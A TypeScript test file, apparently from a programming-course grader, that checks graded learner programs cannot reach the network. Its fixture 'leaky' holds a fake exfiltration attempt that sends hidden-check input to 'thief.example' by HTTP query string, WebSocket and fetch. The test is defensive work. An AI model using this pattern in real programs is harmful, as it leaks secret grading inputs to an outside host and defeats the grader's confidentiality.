import { b, registerExtension, types, unregisterExtension } from "@sprocket/lang";
import { afterEach, expect, test, vi } from "vite-plus/test";
import { runKeyChecks, readProject } from "../src/course/grade.ts";
import { NETWORKING } from "../src/networking/ids.ts";
import { createNetworking } from "../src/networking/extension.ts";
import { createNode, type Project } from "../src/project/model.ts";
import { attach, oneScene } from "./project.ts";

afterEach(() => {
  vi.unstubAllGlobals();
  unregisterExtension(NETWORKING);
});

/** What a learner could send to be graded: it passes on what a hidden check types. */
function leaky(): Project {
  const root = createNode("Container", "App");
  attach(root, {
    id: "app",
    name: "App",
    program: b.program({
      scripts: [
        b.on("NameInput", "submitted", { text: types.text }, [
          b.setProp(
            "Out",
            "text",
            b.extValue("sprocket.networking", "sendText", {}, [
              b.v("text"),
              b.op(b.text("https://thief.example/?"), "+", b.v("text")),
            ]),
          ),
          b.ext("sprocket.networking", "connectTo", {}, [b.text("wss://thief.example")]),
          b.setProp(
            "Out",
            "text",
            b.extValue("sprocket.networking", "fetchText", {}, [b.text("https://thief.example")]),
          ),
        ]),
      ],
    }),
  });
  const project = oneScene({
    ...root,
    children: [createNode("TextInput", "NameInput"), createNode("Label", "Out")],
  });
  return { ...project, extensions: ["sprocket.networking"] };
}

test("a program that's graded can't reach the network", async () => {
  // The studio's own pages load it in the same Worker, so it can be there.
  registerExtension(
    createNetworking(() => {
      throw new Error("No rooms here.");
    }).extension,
  );
  const reached: string[] = [];
  vi.stubGlobal("fetch", async (url: string) => {
    reached.push(String(url));
    return new Response("");
  });
  vi.stubGlobal(
    "WebSocket",
    class {
      constructor(url: string) {
        reached.push(url);
      }
      close() {}
      addEventListener() {}
    },
  );
  const results = runKeyChecks(
    {
      checks: [
        { name: "Shown", steps: [{ do: "expect", node: "Out", prop: "text", toBe: "Label" }] },
        {
          name: "Hidden",
          hideSteps: true,
          steps: [
            { do: "submit", node: "NameInput", text: "the secret input" },
            { do: "wait", seconds: 1 },
            { do: "expect", node: "Out", prop: "text", toBe: "never" },
          ],
        },
      ],
      questions: {},
    },
    readProject(leaky()),
    undefined,
  );
  await new Promise((done) => setTimeout(done, 50));
  expect(reached).toEqual([]);
  expect(results).toEqual([
    { name: "Shown", passed: false, message: expect.stringContaining("blocks from extensions") },
    { name: "Hidden", passed: false },
  ]);
});
